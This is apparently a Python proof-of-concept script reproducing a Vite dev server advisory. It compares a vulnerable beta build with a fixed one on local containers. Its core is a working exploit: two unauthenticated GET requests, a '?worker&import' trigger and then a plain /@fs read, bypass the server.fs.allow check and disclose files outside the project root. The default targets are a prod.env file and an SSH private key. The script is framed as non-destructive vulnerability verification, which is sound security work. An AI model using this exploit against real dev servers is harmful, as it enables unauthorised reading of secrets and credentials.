#!/usr/bin/env python3
"""GHSA-qppr-rxr4-jjq2 / CVE-2026-140098 -- Vite dev server serves files outside
server.fs.allow after a ?worker&import request registers them in safeModulePaths.

Two requests, no authentication, no preconditions beyond the advisory's own
("the dev server is exposed to the network"):

    1) GET /@fs/<abs-path>?worker&import   -> 200, WorkerWrapper module
       the worker plugin embeds the request-chosen path and, doing so, calls
       fileToDevUrl() -> safeModulePaths.addId(path)
    2) GET /@fs/<abs-path>                -> 200 with the file content
       the safeModulePaths check short-circuits before the fs.allow check

Affected: vite 8.4.0-beta.1.  Fixed: 8.4.0-beta.2.

    python3 poc.py --target http://127.0.0.1:5181 --expect beta.1
    python3 poc.py --target http://127.0.0.1:5182 --expect beta.2

Exit code is 0 only when every row matches what --expect says that build does.
A mismatch prints MISMATCH and exits 1, so the script cannot pass by guessing
which build it is pointed at.

Nothing here is destructive and nothing needs shell access to the target: the
verdict is decided entirely from HTTP responses.
"""

import argparse
import json
import random
import string
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-140098"
GHSA = "GHSA-qppr-rxr4-jjq2"


# --------------------------------------------------------------------------
# transport -- urllib with proxies explicitly disabled. The host has a global
# proxy; hitting a loopback-mapped container port through it hangs, and the
# skill's note about --noproxy applies to python too.
# --------------------------------------------------------------------------
class _NoProxy(urllib.request.ProxyHandler):
    def __init__(self):
        super().__init__({})


def opener():
    return urllib.request.build_opener(_NoProxy())


def get(base, path, op=None):
    url = base.rstrip("/") + path
    op = op or opener()
    try:
        with op.open(urllib.request.Request(url, method="GET"), timeout=20) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)
    except urllib.error.URLError as e:
        raise SystemExit(f"ERROR: cannot reach {url}: {e}. "
                         f"Is the container up and the port mapped?")


# --------------------------------------------------------------------------
# verdict rows
# --------------------------------------------------------------------------
class Run:
    def __init__(self):
        self.rows = []

    def add(self, kind, name, ok, observed, expected):
        # bool-only, so that `ok` cannot be accidentally passed a truthy body
        if not isinstance(ok, bool):
            raise TypeError(f"{name}: ok must be a bool, got {type(ok).__name__}")
        self.rows.append((kind, name, ok, observed, expected))

    def print(self):
        width = max(len(r[1]) for r in self.rows) + 2
        ow = max(len(r[3]) for r in self.rows) + 2
        ew = max(len(r[4]) for r in self.rows) + 2
        print(f"  {'request'.ljust(width)}{'observed'.ljust(ow)}"
              f"{'expected'.ljust(ew)}verdict")
        print("  " + "-" * (width + ow + ew + 7))
        for kind, name, ok, observed, expected in self.rows:
            print(f"  {name.ljust(width)}{observed.ljust(ow)}"
                  f"{expected.ljust(ew)}{'OK' if ok else 'MISMATCH'}")
        return all(r[2] for r in self.rows)


# Files baked into the image outside /app, i.e. outside server.fs.allow.
# Kept as a list because safeModulePaths is process state that is never
# cleared: once a path has been registered by any request, that dev server
# instance keeps serving it. A second run of this script against the same
# container therefore cannot re-observe the 403 -> 200 transition on the same
# path, so it falls back to a path that is still denied. See README "Re-running
# on the same container".
CANDIDATES = [
    ("/srv/secret/prod.env", "prod-env-3d91c7"),
    ("/srv/secret/id_rsa", "ssh-key-9c41af"),
]


def pick_unregistered(base, op):
    """Return (path, marker) that the target currently denies, or None.

    This is a precondition probe, not a result: a path that already answers 200
    was registered by an earlier request in this dev server's lifetime and can
    no longer show the transition.
    """
    for path, marker in CANDIDATES:
        st, _, _ = get(base, f"/@fs{path}", op)
        if st in (403, 404):
            return path, marker
    return None


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True,
                    help="base URL of the Vite dev server, e.g. http://127.0.0.1:5181")
    ap.add_argument("--expect", required=True, choices=["beta.1", "beta.2"],
                    help="beta.1 = vulnerable (8.4.0-beta.1), "
                         "beta.2 = fixed (8.4.0-beta.2)")
    ap.add_argument("--path", default=None,
                    help="absolute path to read; must exist in the target and be "
                         "outside server.fs.allow. Default: first candidate the "
                         "target still denies")
    ap.add_argument("--marker", default=None,
                    help="literal that must appear in the disclosed file")
    ap.add_argument("--json", action="store_true", help="machine-readable summary")
    args = ap.parse_args()

    base = args.target
    nonce = "".join(random.choice("0123456789abcdef") for _ in range(8))

    print(f"{CVE} / {GHSA} -- vite dev server /@fs allow-list bypass")
    print(f"target   : {base}")
    print(f"expecting: {args.expect} "
          f"({'8.4.0-beta.1 vulnerable' if args.expect == 'beta.1' else '8.4.0-beta.2 fixed'})")

    op = opener()

    if args.path:
        abs_path = args.path if args.path.startswith("/") else "/" + args.path
        marker = args.marker
        if marker is None:
            raise SystemExit("ERROR: --path needs --marker, so the read is "
                             "asserted on file content and not on HTTP 200.")
    else:
        picked = pick_unregistered(base, op)
        if picked is None:
            raise SystemExit(
                "ERROR: every candidate path is already served by this dev server.\n"
                "  safeModulePaths is never cleared, so a container that has already\n"
                "  been exploited keeps serving the path it registered. Re-create the\n"
                "  container to observe the 403 -> 200 transition again:\n"
                "    docker rm -f viteb1 && docker run -itd -p 127.0.0.1:5181:5173 "
                "--name viteb1 yixuan/vite:8.4.0-beta.1\n"
                "  (--path/--marker overrides the probe if the target has other files.)")
        abs_path, marker = picked
        if args.marker:
            marker = args.marker

    print(f"file     : {abs_path}  (marker {marker!r}, run nonce {nonce})")
    print()

    run = Run()

    # --- row 0: the server is actually a Vite dev server --------------------
    st, body, hdr = get(base, "/", op)
    is_vite = st == 200 and b"/@vite/client" in body
    run.add("control", "control   GET / (dev server alive)",
            is_vite, f"HTTP {st}" + (" +/@vite/client" if is_vite else " NO VITE"),
            "HTTP 200 +/@vite/client")

    # --- row 1: before registration, the fs.allow check denies --------------
    # Both builds must deny here. If this row fails, the lab is misconfigured
    # (e.g. the file is inside the project root) and no later row means anything.
    st, body, hdr = get(base, f"/@fs{abs_path}", op)
    denied_before = st in (403, 404)
    run.add("control", "control   GET /@fs/<file> (before)",
            denied_before,
            f"HTTP {st} " + ("Restricted" if b"Restricted" in body else "other"),
            "HTTP 403 Restricted")

    # --- row 2: the trigger is answered on BOTH builds ----------------------
    # Worth its own row: beta.2 still returns 200 for the trigger request. The
    # fix did not remove the endpoint, it changed what the endpoint registers.
    # A reader who only checked "trigger returns 200" would call both builds
    # vulnerable.
    st_t, body_t, hdr_t = get(base, f"/@fs{abs_path}?worker&import", op)
    is_wrapper = st_t == 200 and b"WorkerWrapper" in body_t
    embeds_path = abs_path.encode() in body_t
    run.add("control", "control   GET ?worker&import (trigger)",
            is_wrapper and embeds_path,
            f"HTTP {st_t} " + ("wrapper+path" if is_wrapper and embeds_path
                               else "no wrapper"),
            "HTTP 200 wrapper+path")

    # --- row 3: THE differential -------------------------------------------
    # beta.1: the previous request registered the path, so the same GET that was
    #         denied above now returns the file.
    # beta.2: still denied, because fileToDevUrl only registers when
    #         server.fs.strict === "extended".
    st, body, hdr = get(base, f"/@fs{abs_path}", op)
    disclosed = st == 200 and marker.encode() in body
    still_denied = st == 403

    if args.expect == "beta.1":
        run.add("exploit", "exploit   GET /@fs/<file> (after)",
                disclosed,
                f"HTTP {st} " + ("DISCLOSED" if disclosed else "not disclosed"),
                "HTTP 200 file content")
    else:
        run.add("fixed", "fixed     GET /@fs/<file> (after)",
                still_denied,
                f"HTTP {st} " + ("Restricted" if still_denied else "DISCLOSED"),
                "HTTP 403 Restricted")

    # --- row 4: something that is NOT the differential, to keep the claim
    # honest: on beta.1 an asset *inside* the project root is served on both
    # builds, so "everything under /@fs now works" is excluded.
    st, body, hdr = get(base, "/@fs/app/main.js", op)
    run.add("control", "control   GET /@fs/app/main.js (in-root)",
            st == 200, f"HTTP {st}", "HTTP 200")

    # --- row 5: fs.deny is NOT bypassed -------------------------------------
    # The advisory says deny-list matches keep working after registration.
    # Testing a second, deny-listed file keeps the scope of the bug accurate:
    # this is an allow-list bypass, not a blanket file read.
    st_t, _, _ = get(base, f"/@fs/srv/secret/.env?worker&import", op)
    st, body, hdr = get(base, "/@fs/srv/secret/.env", op)
    run.add("control", "control   GET /@fs/.env (deny-listed)",
            st == 403, f"HTTP {st}" + (" Registered" if st_t == 200 else ""),
            "HTTP 403 (deny wins)")

    ok_all = run.print()
    print()

    if not ok_all:
        bad = [r for r in run.rows if not r[2]]
        print(f"MISMATCH: {len(bad)} row(s) disagree with --expect {args.expect}")
        for kind, name, ok, observed, expected in bad:
            print(f"  - {name.strip()}: observed {observed}, expected {expected}")
        print()
        if args.expect == "beta.1":
            print("REPRO_VERDICT: FAIL -- beta.1 did not disclose the file")
        else:
            print("REPRO_VERDICT: FAIL -- beta.2 did not deny the file after the "
                  "trigger; the fix is not in effect")
        return 1

    if args.expect == "beta.1":
        print("HEADLINE: CONFIRMED -- two unauthenticated GETs made the dev server "
              "return a file outside server.fs.allow")
        print(f"REPRO_VERDICT: PASS beta.1 disclosed {abs_path} "
              f"(marker {marker!r}) after ?worker&import registered it")
    else:
        print("HEADLINE: CONFIRMED -- the same two GETs are refused on beta.2; "
              "the trigger still returns 200 but registers nothing")
        print(f"REPRO_VERDICT: PASS beta.2 kept {abs_path} at HTTP 403 after the "
              f"trigger (deny-list file also still 403)")

    if args.json:
        print(json.dumps({"cve": CVE, "ghsa": GHSA, "expect": args.expect,
                          "target": base, "path": abs_path,
                          "rows": [{"name": r[1].strip(), "ok": r[2],
                                    "observed": r[3], "expected": r[4]}
                                   for r in run.rows]}, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
